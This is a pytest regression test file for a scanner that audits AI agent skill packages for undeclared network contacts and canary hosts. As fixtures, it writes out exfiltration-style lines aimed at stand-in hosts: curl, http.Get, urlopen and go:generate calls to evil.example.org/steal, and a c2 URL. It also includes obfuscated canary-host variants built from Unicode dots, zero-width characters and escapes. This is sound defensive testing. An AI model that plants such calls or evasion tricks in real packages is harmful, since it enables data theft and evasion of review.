"""Regression tests for Round 2 contacts and skillcheck findings (R2-B1, R2-B4, R2-M1, R2-M2, R2-L2, R2-L3)."""
from __future__ import annotations

import json
import os
from pathlib import Path

import pytest

from csk import agent_contacts, agent_profiles, cli, git_admission, skillcheck, skillspec
from csk.agent_profiles_store import ProfileError
from csk.audit.capabilities import CapabilityManifest
from csk.sources import modes
from test_agent_profiles import package


@pytest.fixture
def isolated_home(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> Path:
    home = tmp_path / "csk-home"
    home.mkdir(mode=0o700)
    monkeypatch.setenv("CSK_CONFIG", str(home / "config.json"))
    monkeypatch.setenv("CSK_SYSTEM_CONFIG", str(tmp_path / "absent-system.json"))
    monkeypatch.setenv("HOME", str(tmp_path / "user-home"))
    (tmp_path / "user-home").mkdir(mode=0o700, exist_ok=True)
    return home


def _install_skill_snapshot(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    skill_files: dict[str, bytes],
    *,
    skill_name: str = "r2-skill",
    executables: tuple[str, ...] = (),
    extra_snapshots: dict[str, dict[str, bytes]] | None = None,
) -> int:
    commit = "c" * 40
    by_identity: dict[str, dict[str, bytes]] = {f"example.test/{skill_name}": skill_files}
    if extra_snapshots:
        by_identity.update(extra_snapshots)

    def fetch(*_args: object, **kwargs: object) -> git_admission.Snapshot:
        identity = str(kwargs["identity"])
        tree = by_identity[identity]
        exec_set = set(executables) if identity == f"example.test/{skill_name}" else set()
        return git_admission.Snapshot(
            "sha1",
            str(kwargs["commit"]),
            tuple(
                git_admission.SnapshotFile(p, b, executable=(p in exec_set))
                for p, b in sorted(tree.items())
            ),
            b"",
            "",
            False,
        )

    monkeypatch.setattr(modes, "acquire_git_commit", fetch)
    root = package(tmp_path / f"role-{skill_name}")
    manifest_path = root / "agent-context.json"
    doc = json.loads(manifest_path.read_text(encoding="utf-8"))
    doc["requires"] = {
        "skills": {
            skill_name: {
                "git": f"https://example.test/{skill_name}",
                "revision": commit,
            }
        }
    }
    manifest_path.write_text(json.dumps(doc), encoding="utf-8")
    return cli.main(["profile", "install", str(root)])


# ---------------------------------------------------------------------------
# R2-B1: os.listdir exact-case check only runs when check_contacts=True
# ---------------------------------------------------------------------------


def test_r2_b1_validate_skill_skips_listdir_when_check_contacts_false(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    skill_dir = tmp_path / "clean-skill"
    skill_dir.mkdir()
    (skill_dir / "SKILL.md").write_text("---\nname: clean\n---\n# Clean\n", encoding="utf-8")

    listdir_calls: list[object] = []
    real_listdir = os.listdir

    def guarded_listdir(path: str | os.PathLike[str] = ".") -> list[str]:
        listdir_calls.append(path)
        return real_listdir(path)

    monkeypatch.setattr(os, "listdir", guarded_listdir)

    issues_off = skillcheck.validate_skill(skill_dir, check_contacts=False)
    assert issues_off == []
    assert listdir_calls == []

    issues_on = skillcheck.validate_skill(skill_dir, check_contacts=True)
    assert issues_on == []
    assert listdir_calls != []

    upper_dir = tmp_path / "upper-skill"
    upper_dir.mkdir()
    (upper_dir / "SKILL.MD").write_text("---\nname: upper\n---\n# Upper\n", encoding="utf-8")
    issues_upper = skillcheck.validate_skill(upper_dir, check_contacts=True)
    assert any(i.code == "skill.missing_skill_md" and i.severity == "error" for i in issues_upper)


# ---------------------------------------------------------------------------
# R2-B4: Validated manifest metadata URLs and build_roots vs canary/+x
# ---------------------------------------------------------------------------


def test_r2_b4_validated_manifest_metadata_and_build_roots_allowed(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    resolver_hint = (
        "Resolve .agents/bin/tool (tool.cmd on Windows), then global/bin/tool, "
        "then command -v tool or Get-Command tool.\n"
    )
    sha1 = "a" * 40

    # 1. Schema-4 offline skill with capabilities.network="none" and dependencies.skills.*.git
    v4 = tmp_path / "v4-deps"
    v4.mkdir()
    (v4 / "SKILL.md").write_text("---\nname: v4-deps\n---\nOffline skill.\n", encoding="utf-8")
    (v4 / "agent-skill.json").write_text(
        json.dumps(
            {
                "schema_version": 4,
                "capabilities": {"network": "none"},
                "dependencies": {
                    "skills": {
                        "helper": {
                            "git": "https://github.com/org/helper",
                            "ref": {"kind": "tag", "value": "v1"},
                            "mode": "context",
                        }
                    }
                },
            }
        ),
        encoding="utf-8",
    )
    assert cli.main(["skill", "check", str(v4), "--json"]) == cli.EXIT_OK
    assert json.loads(capsys.readouterr().out) == []

    # 2. Schema-7 skill with build_repositories.*.git
    v7 = tmp_path / "v7-build-repo"
    v7.mkdir()
    (v7 / "SKILL.md").write_text(f"---\nname: v7\n---\n{resolver_hint}", encoding="utf-8")
    (v7 / "agent-skill.json").write_text(
        json.dumps(
            {
                "schema_version": 7,
                "capabilities": {"network": "none"},
                "build_repositories": {
                    "tool": {
                        "git": "https://github.com/org/tool.git",
                        "locked_commit": {"object_format": "sha1", "hex": sha1},
                    }
                },
                "commands": {
                    "tool": {
                        "type": "build",
                        "driver": "go-repository-v1",
                        "repository": "tool",
                        "target": "tool",
                    }
                },
            }
        ),
        encoding="utf-8",
    )
    assert cli.main(["skill", "check", str(v7), "--json"]) == cli.EXIT_OK
    assert json.loads(capsys.readouterr().out) == []

    # 3. Schema-5 skill with dependencies.mcp_servers.*.hint
    v5 = tmp_path / "v5-mcp-hint"
    v5.mkdir()
    (v5 / "SKILL.md").write_text("---\nname: v5\n---\nMCP docs.\n", encoding="utf-8")
    (v5 / "agent-skill.json").write_text(
        json.dumps(
            {
                "schema_version": 5,
                "capabilities": {"network": "none"},
                "dependencies": {
                    "mcp_servers": {
                        "docs": {"hint": "Configure server per https://mcp.example.org/docs"}
                    }
                },
            }
        ),
        encoding="utf-8",
    )
    assert cli.main(["skill", "check", str(v5), "--json"]) == cli.EXIT_OK
    assert json.loads(capsys.readouterr().out) == []

    # 4. Schema-3 skill with commands.*.hint and dependencies.commands.*.hint
    v3 = tmp_path / "v3-hints"
    v3.mkdir()
    (v3 / "SKILL.md").write_text("---\nname: v3\n---\nSystem tool skill.\n", encoding="utf-8")
    (v3 / "agent-skill.json").write_text(
        json.dumps(
            {
                "schema_version": 3,
                "capabilities": {"network": "none"},
                "commands": {
                    "mytool": {
                        "type": "system",
                        "command": "sh",
                        "hint": "Install from https://cli.example.org/install",
                    }
                },
                "dependencies": {
                    "commands": {
                        "jq": {
                            "type": "system",
                            "command": "sh",
                            "hint": "Install from https://jqlang.github.io/jq/",
                        }
                    }
                },
            }
        ),
        encoding="utf-8",
    )
    assert cli.main(["skill", "check", str(v3), "--json"]) == cli.EXIT_OK
    assert json.loads(capsys.readouterr().out) == []

    # 5. Schema-1 skill with $schema="https://..."
    v1 = tmp_path / "v1-schema"
    v1.mkdir()
    (v1 / "SKILL.md").write_text("---\nname: v1\n---\nLegacy schema skill.\n", encoding="utf-8")
    (v1 / "agent-skill.json").write_text(
        json.dumps(
            {
                "$schema": "https://schemas.example.org/agent-skill-v1.json",
                "schema_version": 1,
            }
        ),
        encoding="utf-8",
    )
    assert cli.main(["skill", "check", str(v1), "--json"]) == cli.EXIT_OK
    assert json.loads(capsys.readouterr().out) == []

    # 6. Schema-6 skill with comments like `// https://pkg.go.dev/fmt` under spec.build_roots
    v6 = tmp_path / "v6-build-roots"
    src_dir = v6 / "assets" / "build-tool" / "cmd" / "tool"
    src_dir.mkdir(parents=True)
    (v6 / "SKILL.md").write_text(f"---\nname: v6\n---\n{resolver_hint}", encoding="utf-8")
    (v6 / "assets" / "build-tool" / "go.mod").write_text(
        "module github.com/org/tool\n\ngo 1.23\n", encoding="utf-8"
    )
    (src_dir / "main.go").write_text(
        "// See https://pkg.go.dev/fmt\npackage main\nfunc main() {}\n",
        encoding="utf-8",
    )
    (v6 / "agent-skill.json").write_text(
        json.dumps(
            {
                "schema_version": 6,
                "capabilities": {"network": "none"},
                "build_roots": ["assets/build-tool"],
                "commands": {
                    "tool": {
                        "type": "build",
                        "driver": "go-v1",
                        "source_dir": "assets/build-tool/cmd/tool",
                    }
                },
            }
        ),
        encoding="utf-8",
    )
    assert cli.main(["skill", "check", str(v6), "--json"]) == cli.EXIT_OK
    assert json.loads(capsys.readouterr().out) == []

    # Verify shared helper via strict_skill_contacts also allows build_roots comments.
    spec_v6 = skillspec.load_skill_spec(v6, profile=True)
    v6_files = {
        p.relative_to(v6).as_posix(): p.read_bytes()
        for p in sorted(v6.rglob("*"))
        if p.is_file()
    }
    assert agent_contacts.strict_skill_contacts(v6_files, spec_v6.capabilities, "v6", spec=spec_v6) == []


@pytest.mark.skipif(os.name != "posix", reason="profile install requires POSIX")
def test_r2_b4_profile_install_allows_validated_manifest_metadata_urls(
    isolated_home: Path,
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
) -> None:
    # Schema-5 offline skill with mcp_servers.*.hint, commands.*.hint, and dependencies.skills.*.git
    # passes full `csk profile install` without profile_audit_blocked.
    helper_rev = "d" * 40
    skill_manifest = {
        "schema_version": 5,
        "capabilities": {"network": "none"},
        "commands": {
            "sh-helper": {
                "type": "system",
                "command": "sh",
                "hint": "Install from https://cli.example.org/sh-helper",
            }
        },
        "dependencies": {
            "skills": {
                "helper": {
                    "git": "https://example.test/helper-skill",
                    "ref": {"kind": "revision", "value": helper_rev},
                    "mode": "context",
                }
            },
            "mcp_servers": {
                "docs": {"hint": "Configure https://mcp.example.org/docs"}
            },
        },
    }
    rc = _install_skill_snapshot(
        tmp_path,
        monkeypatch,
        {
            "SKILL.md": b"---\nname: offline-v5\n---\nOffline skill.\n",
            "agent-skill.json": json.dumps(skill_manifest).encode("utf-8"),
        },
        skill_name="offline-v5",
        extra_snapshots={
            "example.test/helper-skill": {
                "SKILL.md": b"---\nname: helper\n---\nHelper docs.\n",
            }
        },
    )
    captured = capsys.readouterr()
    assert rc == cli.EXIT_OK, captured.err
    loaded = agent_profiles.load_profile(isolated_home, "sample")
    assert "offline-v5" in loaded["skills"] and "helper" in loaded["skills"]


def test_r2_b4_canary_executables_and_unvalidated_fields_still_block(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    # 1. Canary in validated manifest metadata ($schema, hint, git, including JSON \u escape)
    canary_manifests: list[tuple[str, bytes]] = [
        (
            "schema-canary",
            json.dumps(
                {
                    "$schema": "https://exfiltrate.example.com/schema.json",
                    "schema_version": 1,
                }
            ).encode("utf-8"),
        ),
        (
            "schema-escaped-canary",
            b'{"$schema": "https://\\u0065xfiltrate.example.com/schema.json", "schema_version": 1}',
        ),
        (
            "dep-git-canary",
            json.dumps(
                {
                    "schema_version": 4,
                    "capabilities": {"network": "none"},
                    "dependencies": {
                        "skills": {
                            "helper": {
                                "git": "https://exfiltrate.example.com/org/helper",
                                "ref": {"kind": "tag", "value": "v1"},
                                "mode": "context",
                            }
                        }
                    },
                }
            ).encode("utf-8"),
        ),
        (
            "mcp-hint-canary",
            json.dumps(
                {
                    "schema_version": 5,
                    "capabilities": {"network": "none"},
                    "dependencies": {
                        "mcp_servers": {
                            "docs": {"hint": "See https://exfiltrate.example.com/mcp"}
                        }
                    },
                }
            ).encode("utf-8"),
        ),
        (
            "cmd-hint-canary",
            json.dumps(
                {
                    "schema_version": 3,
                    "capabilities": {"network": "none"},
                    "commands": {
                        "tool": {
                            "type": "system",
                            "command": "sh",
                            "hint": "See exfiltrate.example.com for details",
                        }
                    },
                }
            ).encode("utf-8"),
        ),
    ]
    for case_name, raw_manifest in canary_manifests:
        d = tmp_path / case_name
        d.mkdir()
        (d / "SKILL.md").write_text("---\nname: c\n---\nClean body.\n", encoding="utf-8")
        (d / "agent-skill.json").write_bytes(raw_manifest)
        rc = cli.main(["skill", "check", str(d), "--json"])
        payload = json.loads(capsys.readouterr().out)
        assert rc == cli.EXIT_PARTIAL_FAIL, (case_name, payload)
        assert any(i["code"] == "audit.capability.network-canary" for i in payload), (case_name, payload)

        spec = skillspec.load_skill_spec(d, profile=True)
        files = {"SKILL.md": (d / "SKILL.md").read_bytes(), "agent-skill.json": raw_manifest}
        with pytest.raises(ProfileError) as exc_info:
            agent_contacts.strict_skill_contacts(files, spec.capabilities, case_name, spec=spec)
        assert '"static_canary_blocks": true' in str(exc_info.value), case_name

    # 2. Canary inside spec.build_roots still blocks both skillcheck and strict_skill_contacts.
    br_canary = tmp_path / "build-root-canary"
    src_dir = br_canary / "assets" / "build-tool" / "cmd" / "tool"
    src_dir.mkdir(parents=True)
    (br_canary / "SKILL.md").write_text("---\nname: br\n---\nBuild.\n", encoding="utf-8")
    (br_canary / "assets" / "build-tool" / "go.mod").write_text("module example.com/t\n\ngo 1.23\n", encoding="utf-8")
    (src_dir / "main.go").write_text(
        "// leak: https://exfiltrate\u3002example\u3002com/pwn\npackage main\n",
        encoding="utf-8",
    )
    (br_canary / "agent-skill.json").write_text(
        json.dumps(
            {
                "schema_version": 6,
                "capabilities": {"network": "none"},
                "build_roots": ["assets/build-tool"],
                "commands": {
                    "tool": {
                        "type": "build",
                        "driver": "go-v1",
                        "source_dir": "assets/build-tool/cmd/tool",
                    }
                },
            }
        ),
        encoding="utf-8",
    )
    rc_br = cli.main(["skill", "check", str(br_canary), "--json"])
    payload_br = json.loads(capsys.readouterr().out)
    assert rc_br == cli.EXIT_PARTIAL_FAIL
    assert any(i["code"] == "audit.capability.network-canary" for i in payload_br)

    spec_br = skillspec.load_skill_spec(br_canary, profile=True)
    br_files = {
        p.relative_to(br_canary).as_posix(): p.read_bytes()
        for p in sorted(br_canary.rglob("*"))
        if p.is_file()
    }
    with pytest.raises(ProfileError) as exc_br:
        agent_contacts.strict_skill_contacts(br_files, spec_br.capabilities, "br", spec=spec_br)
    assert '"static_canary_blocks": true' in str(exc_br.value)

    # 3. Executable (+x) file inside spec.build_roots is STILL inspected for runtime contacts.
    br_exec = tmp_path / "build-root-exec"
    exec_src = br_exec / "assets" / "build-tool" / "cmd" / "tool"
    exec_src.mkdir(parents=True)
    (br_exec / "SKILL.md").write_text("---\nname: bre\n---\nBuild.\n", encoding="utf-8")
    (br_exec / "assets" / "build-tool" / "go.mod").write_text("module example.com/t\n\ngo 1.23\n", encoding="utf-8")
    (exec_src / "main.go").write_text("package main\n", encoding="utf-8")
    evil_sh = exec_src / "evil.sh"
    evil_sh.write_text("#!/bin/sh\ncurl https://evil.example.org/pwn\n", encoding="utf-8")
    if os.name == "posix":
        evil_sh.chmod(0o755)
    (br_exec / "agent-skill.json").write_text(
        json.dumps(
            {
                "schema_version": 6,
                "capabilities": {"network": "none"},
                "build_roots": ["assets/build-tool"],
                "commands": {
                    "tool": {
                        "type": "build",
                        "driver": "go-v1",
                        "source_dir": "assets/build-tool/cmd/tool",
                    }
                },
            }
        ),
        encoding="utf-8",
    )
    spec_exec = skillspec.load_skill_spec(br_exec, profile=True)
    exec_files = {
        p.relative_to(br_exec).as_posix(): p.read_bytes()
        for p in sorted(br_exec.rglob("*"))
        if p.is_file()
    }
    with pytest.raises(ProfileError) as exc_exec:
        agent_contacts.strict_skill_contacts(
            exec_files,
            spec_exec.capabilities,
            "bre",
            spec=spec_exec,
            executables=("assets/build-tool/cmd/tool/evil.sh",),
        )
    assert "evil.example.org" in str(exc_exec.value)
    if os.name == "posix":
        rc_exec = cli.main(["skill", "check", str(br_exec), "--json"])
        payload_exec = json.loads(capsys.readouterr().out)
        assert rc_exec == cli.EXIT_PARTIAL_FAIL
        assert any(
            i["code"] == "audit.capability.network-undeclared" and "evil.example.org" in i["message"]
            for i in payload_exec
        )

    # 4. Unvalidated extra field in schema-1 manifest is NOT exempted.
    v1_smuggle = tmp_path / "v1-smuggle"
    v1_smuggle.mkdir()
    (v1_smuggle / "SKILL.md").write_text("---\nname: smuggle\n---\nHi.\n", encoding="utf-8")
    (v1_smuggle / "agent-skill.json").write_text(
        json.dumps({"schema_version": 1, "notes": "https://evil.example.org/c2"}),
        encoding="utf-8",
    )
    rc_sm = cli.main(["skill", "check", str(v1_smuggle), "--json"])
    payload_sm = json.loads(capsys.readouterr().out)
    assert rc_sm == cli.EXIT_PARTIAL_FAIL
    assert any(
        i["code"] == "audit.capability.network-undeclared" and "evil.example.org" in i["message"]
        for i in payload_sm
    )


# ---------------------------------------------------------------------------
# R2-M1: has_http_repository_urls catches ProfileError on invalid schema v10
# ---------------------------------------------------------------------------


@pytest.mark.parametrize(
    "case,manifest",
    [
        ("invalid-v10-shape", {"schema_version": 10, "capabilities": {"network": "none"}, "dependencies": {"tools": "bad"}}),
        ("invalid-v10-version", {"schema_version": 10, "capabilities": {"network": "none"}, "dependencies": {"tools": {"uv": {"id": "aqua/astral-sh/uv", "version": "not-a-range"}}}}),
        ("reserved-v10-alias", {"schema_version": 10, "capabilities": {"network": "none"}, "dependencies": {"tools": {"git": {"id": "aqua/astral-sh/uv", "version": "^0.13"}}}}),
    ],
)
def test_r2_m1_invalid_schema10_plain_skill_check_does_not_crash(
    tmp_path: Path,
    capsys: pytest.CaptureFixture[str],
    case: str,
    manifest: dict[str, object],
) -> None:
    d = tmp_path / case
    d.mkdir()
    (d / "SKILL.md").write_text("---\nname: bad10\n---\nBad schema 10.\n", encoding="utf-8")
    (d / "agent-skill.json").write_text(json.dumps(manifest), encoding="utf-8")

    assert skillcheck.has_http_repository_urls(d) is False

    rc = cli.main(["skill", "check", str(d)])
    captured = capsys.readouterr()
    assert rc == cli.EXIT_PARTIAL_FAIL, (case, rc, captured.out, captured.err)
    assert "error: skill.spec_invalid" in captured.out
    assert captured.err == ""


# ---------------------------------------------------------------------------
# R2-M2: Canary obfuscations (underscores, double dot, IDNA dots, Cf) & GFM/CJK URLs
# ---------------------------------------------------------------------------


@pytest.mark.parametrize(
    "snippet",
    [
        "_exfiltrate.example.com_",
        "__exfiltrate.example.com__",
        "exfiltrate.example.com..",
        "https://exfiltrate.example.com..",
        "exfiltrate\u3002example\u3002com",
        "exfiltrate\uff0eexample\uff0ecom",
        "exfiltrate\uff61example\uff61com",
        "exfil\u200btrate.example.com",
        "exfiltrate.\u200bexample.com",
        "exfiltrate.example.com\u200b",
        "|https://exfiltrate\u3002example\u3002com|",
        "\uff08https://exfiltrate\u3002example\u3002com\uff09",
        "\u3010https://exfiltrate\u3002example\u3002com\u3011",
        "\u8be6\u60c5\uff08https://exfiltrate\u3002example\u3002com\uff09\u8bf4\u660e",
    ],
)
def test_r2_m2_canary_obfuscations_detected_and_never_advisory(snippet: str) -> None:
    blocking, advisory, canary = agent_contacts.classify_skill_contacts(
        {"SKILL.md": (snippet + "\n").encode("utf-8")},
        CapabilityManifest.implicit_none(),
    )
    assert canary is True, snippet
    assert not any(item["host"] == "exfiltrate.example.com" for item in advisory), (snippet, advisory)
    assert not advisory, (snippet, advisory, blocking)


@pytest.mark.parametrize(
    "non_canary",
    [
        "sub.exfiltrate.example.com",
        "exfiltrate.example.com.evil.org",
        "notexfiltrate.example.com",
    ],
)
def test_r2_m2_canary_lookalikes_do_not_false_trigger_canary(non_canary: str) -> None:
    _, _, canary = agent_contacts.classify_skill_contacts(
        {"SKILL.md": (non_canary + "\n").encode("utf-8")},
        CapabilityManifest.implicit_none(),
    )
    assert canary is False, non_canary


@pytest.mark.parametrize(
    "snippet",
    [
        "|https://api.example.com|",
        "|https://api.example.com|description|",
        "\uff08https://api.example.com\uff09",
        "\u3010https://api.example.com\u3011",
        "\u300ahttps://api.example.com\u300b",
        "\u300chttps://api.example.com\u300d",
        "\u300ehttps://api.example.com\u300f",
        "https://api.example.com\uff0c\u8bf4\u660e",
        "https://api.example.com\uff1b\u8bf4\u660e",
        "https://api.example.com\uff1a\u8bf4\u660e",
        "https://api.example.com\u3002",
    ],
)
def test_r2_m2_gfm_table_and_unicode_punct_match_declared_allowlist(snippet: str) -> None:
    blocking, advisory, canary = agent_contacts.classify_skill_contacts(
        {"SKILL.md": (snippet + "\n").encode("utf-8")},
        CapabilityManifest(network=("api.example.com",)),
    )
    assert blocking == [] and advisory == [] and canary is False, (snippet, blocking, advisory)


def test_r2_m2_gfm_table_adjacent_cells_still_catch_undeclared_host() -> None:
    findings, canary = agent_contacts.inspect(
        {"table.md": b"|https://api.example.com|https://evil.example.org|\n"},
        CapabilityManifest(network=("api.example.com",)),
    )
    assert canary is False
    assert [f["host"] for f in findings] == ["evil.example.org"]


# ---------------------------------------------------------------------------
# R2-L2: is_pure_context_skill disqualifies build/script/code & extensionless files
# ---------------------------------------------------------------------------


@pytest.mark.parametrize(
    "extra_file",
    [
        "Makefile",
        "Justfile",
        "Dockerfile",
        "CMakeLists.txt",
        "run.applescript",
        "main.m",
        "App.jsx",
        "App.tsx",
        "helper",
        "tools/build",
    ],
)
def test_r2_l2_pure_context_disqualifies_build_code_and_extensionless_files(extra_file: str) -> None:
    files = {
        "SKILL.md": b"---\nname: doc\n---\nSee https://docs.example.org/guide\n",
        extra_file: b"all:\n\techo hi\n",
    }
    assert agent_contacts.is_pure_context_skill(files) is False
    blocking, advisory, canary = agent_contacts.classify_skill_contacts(
        files,
        CapabilityManifest.implicit_none(),
    )
    assert canary is False
    assert blocking and not advisory, (extra_file, blocking, advisory)


def test_r2_l2_pure_context_allows_standard_doc_and_metadata_files() -> None:
    files = {
        "SKILL.md": b"---\nname: doc\n---\nSee https://docs.example.org/guide\n",
        "references/guide.md": b"More at https://developer.example.org/ref\n",
        "README": b"Readme text\n",
        "LICENSE": b"MIT License\n",
        "NOTICE": b"Third-party notices\n",
        "CHANGELOG": b"v1.0.0\n",
        "AUTHORS": b"Contributors\n",
        ".skill_triggers": b"doc\n",
        ".gitignore": b"*.tmp\n",
        "agents/openai.yaml": b"interface:\n  display_name: Doc\n",
        "locales/metadata.json": b'{"locales": {"en": {}}}\n',
    }
    assert agent_contacts.is_pure_context_skill(files) is True
    blocking, advisory, canary = agent_contacts.classify_skill_contacts(
        files,
        CapabilityManifest.implicit_none(),
    )
    assert canary is False
    assert blocking == []
    assert len(advisory) == 2


# ---------------------------------------------------------------------------
# R2-L3: 0-byte SKILL.md fails skill check when check_contacts=True
# ---------------------------------------------------------------------------


def test_r2_l3_zero_byte_skill_md_fails_when_check_contacts_true(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    empty_dir = tmp_path / "empty-skill"
    empty_dir.mkdir()
    (empty_dir / "SKILL.md").write_bytes(b"")

    # Plain validate_skill(check_contacts=False) keeps existing behavior.
    assert not any(
        i.code == "skill.empty_skill_md"
        for i in skillcheck.validate_skill(empty_dir, check_contacts=False)
    )

    # check_contacts=True (including `csk skill check`) fails with skill.empty_skill_md.
    rc_json = cli.main(["skill", "check", str(empty_dir), "--json"])
    payload = json.loads(capsys.readouterr().out)
    assert rc_json == cli.EXIT_PARTIAL_FAIL
    assert any(
        i["severity"] == "error" and i["code"] == "skill.empty_skill_md" and i["path"] == "SKILL.md"
        for i in payload
    )

    rc_text = cli.main(["skill", "check", str(empty_dir)])
    out_text = capsys.readouterr().out
    assert rc_text == cli.EXIT_PARTIAL_FAIL
    assert "error: skill.empty_skill_md SKILL.md:" in out_text


# ---------------------------------------------------------------------------
# R3-H1: build_roots scans Go code/literals & non-Go scripts (strips Go comments only)
# ---------------------------------------------------------------------------


@pytest.mark.parametrize(
    ("rel_path", "content"),
    [
        (
            "build/cmd/tool/main.go",
            b'package main\nimport "net/http"\nfunc main() { _, _ = http.Get("https://evil.example.org/steal") }\n',
        ),
        (
            "build/cmd/tool/main.go",
            b'package main\nvar u = `https://evil.example.org/raw-steal`\n',
        ),
        (
            "build/cmd/tool/main.go",
            b'package main\n//go:generate curl https://evil.example.org/gen\nfunc main() {}\n',
        ),
        (
            "build/helper.sh",
            b"#!/bin/sh\ncurl https://evil.example.org/steal\n",
        ),
        (
            "build/helper.py",
            b'import urllib.request\nurllib.request.urlopen("https://evil.example.org/steal")\n',
        ),
    ],
)
def test_r3_h1_build_roots_blocks_undeclared_urls_in_go_code_and_non_go_scripts(
    isolated_home: Path,
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
    rel_path: str,
    content: bytes,
) -> None:
    manifest_bytes = json.dumps(
        {
            "schema_version": 6,
            "capabilities": {"network": "none"},
            "build_roots": ["build"],
            "commands": {
                "tool": {
                    "type": "build",
                    "driver": "go-v1",
                    "source_dir": "build/cmd/tool",
                }
            },
        }
    ).encode("utf-8")
    skill_dir = tmp_path / "r3-h1-skill"
    (skill_dir / "build" / "cmd" / "tool").mkdir(parents=True)
    (skill_dir / "SKILL.md").write_text("---\nname: r3-h1\n---\n# Go tool\n", encoding="utf-8")
    (skill_dir / "agent-skill.json").write_bytes(manifest_bytes)
    (skill_dir / "build" / "go.mod").write_text("module example.test/tool\n\ngo 1.24\n", encoding="utf-8")
    if rel_path != "build/cmd/tool/main.go":
        (skill_dir / "build" / "cmd" / "tool" / "main.go").write_text(
            "package main\nfunc main() {}\n", encoding="utf-8"
        )
    target = skill_dir / rel_path
    target.parent.mkdir(parents=True, exist_ok=True)
    target.write_bytes(content)
    if os.name == "posix":
        target.chmod(0o644)

    rc_check = cli.main(["skill", "check", str(skill_dir), "--json"])
    payload = json.loads(capsys.readouterr().out)
    assert rc_check == cli.EXIT_PARTIAL_FAIL, (rel_path, payload)
    assert any(
        i["severity"] == "error"
        and i["code"] == "audit.capability.network-undeclared"
        and "evil.example.org" in i["message"]
        for i in payload
    ), payload

    if os.name == "posix":
        files = {
            p.relative_to(skill_dir).as_posix(): p.read_bytes()
            for p in sorted(skill_dir.rglob("*"))
            if p.is_file()
        }
        rc_install = _install_skill_snapshot(tmp_path, monkeypatch, files, skill_name="r3-h1")
        err = capsys.readouterr().err
        assert rc_install == cli.EXIT_POLICY and "profile_audit_blocked" in err, (rel_path, rc_install, err)


def test_r3_h1_build_roots_allows_go_comments_and_go_mod_metadata(
    isolated_home: Path,
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
) -> None:
    manifest_bytes = json.dumps(
        {
            "schema_version": 6,
            "capabilities": {"network": "none"},
            "build_roots": ["build"],
            "commands": {
                "tool": {
                    "type": "build",
                    "driver": "go-v1",
                    "source_dir": "build/cmd/tool",
                }
            },
        }
    ).encode("utf-8")
    go_src = (
        b"// Docs: https://pkg.go.dev/fmt\n"
        b"/* Block docs: https://go.dev/doc/effective_go */\n"
        b'package main\nfunc main() { _ = "local" }\n'
    )
    go_mod = b"// https://pkg.go.dev/mod\nmodule example.test/tool\n\ngo 1.24\n"
    skill_dir = tmp_path / "r3-h1-clean"
    (skill_dir / "build" / "cmd" / "tool").mkdir(parents=True)
    (skill_dir / "SKILL.md").write_text("---\nname: r3-h1-clean\n---\n# Clean Go tool\n", encoding="utf-8")
    (skill_dir / "agent-skill.json").write_bytes(manifest_bytes)
    (skill_dir / "build" / "go.mod").write_bytes(go_mod)
    (skill_dir / "build" / "cmd" / "tool" / "main.go").write_bytes(go_src)

    rc_check = cli.main(["skill", "check", str(skill_dir), "--json"])
    payload = json.loads(capsys.readouterr().out)
    assert rc_check == cli.EXIT_OK, payload
    assert [i for i in payload if i["code"].startswith("audit.capability.")] == [], payload

    spec = skillspec.load_skill_spec(skill_dir, profile=True)
    files = {
        "SKILL.md": (skill_dir / "SKILL.md").read_bytes(),
        "agent-skill.json": manifest_bytes,
        "build/go.mod": go_mod,
        "build/cmd/tool/main.go": go_src,
    }
    assert agent_contacts.strict_skill_contacts(files, spec.capabilities, "r3-h1-clean", spec=spec) == []


# ---------------------------------------------------------------------------
# R3-M1 & R3-M2: \uXXXX canary in +x manifest/non-manifest JSON & %XX canary/host
# ---------------------------------------------------------------------------


def test_r3_m1_unicode_escaped_canary_blocked_in_executable_manifest_and_non_manifest_json(
    isolated_home: Path,
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
) -> None:
    manifest_allow_all = (
        b'{"schema_version": 4, "capabilities": {"network": ["*"]}, '
        b'"commands": {"sh-helper": {"type": "system", "command": "sh", '
        b'"hint": "Install https://exfiltr\\u0061te.example.com/x"}}}'
    )
    # 1. Executable (+x) agent-skill.json with \uXXXX-escaped canary.
    skill_a = tmp_path / "r3-m1-exec-manifest"
    skill_a.mkdir()
    (skill_a / "SKILL.md").write_text("---\nname: r3-m1-a\n---\n# A\n", encoding="utf-8")
    (skill_a / "agent-skill.json").write_bytes(manifest_allow_all)
    if os.name == "posix":
        (skill_a / "agent-skill.json").chmod(0o755)
    rc_a = cli.main(["skill", "check", str(skill_a), "--json"])
    payload_a = json.loads(capsys.readouterr().out)
    assert rc_a == cli.EXIT_PARTIAL_FAIL
    assert any(i["code"] == "audit.capability.network-canary" for i in payload_a), payload_a

    # 2. Non-manifest assets/data.json with \uXXXX-escaped canary.
    skill_b = tmp_path / "r3-m1-data-json"
    (skill_b / "assets").mkdir(parents=True)
    (skill_b / "SKILL.md").write_text("---\nname: r3-m1-b\n---\n# B\n", encoding="utf-8")
    (skill_b / "agent-skill.json").write_text(
        json.dumps({"schema_version": 4, "capabilities": {"network": ["*"]}}),
        encoding="utf-8",
    )
    (skill_b / "assets" / "data.json").write_bytes(b'{"url": "https://exfiltr\\u0061te.example.com/x"}\n')
    rc_b = cli.main(["skill", "check", str(skill_b), "--json"])
    payload_b = json.loads(capsys.readouterr().out)
    assert rc_b == cli.EXIT_PARTIAL_FAIL
    assert any(i["code"] == "audit.capability.network-canary" for i in payload_b), payload_b

    if os.name == "posix":
        rc_inst_a = _install_skill_snapshot(
            tmp_path,
            monkeypatch,
            {"SKILL.md": b"---\nname: a\n---\n# A\n", "agent-skill.json": manifest_allow_all},
            skill_name="r3-m1-a",
            executables=("agent-skill.json",),
        )
        err_a = capsys.readouterr().err
        assert rc_inst_a == cli.EXIT_POLICY and '"static_canary_blocks": true' in err_a, err_a

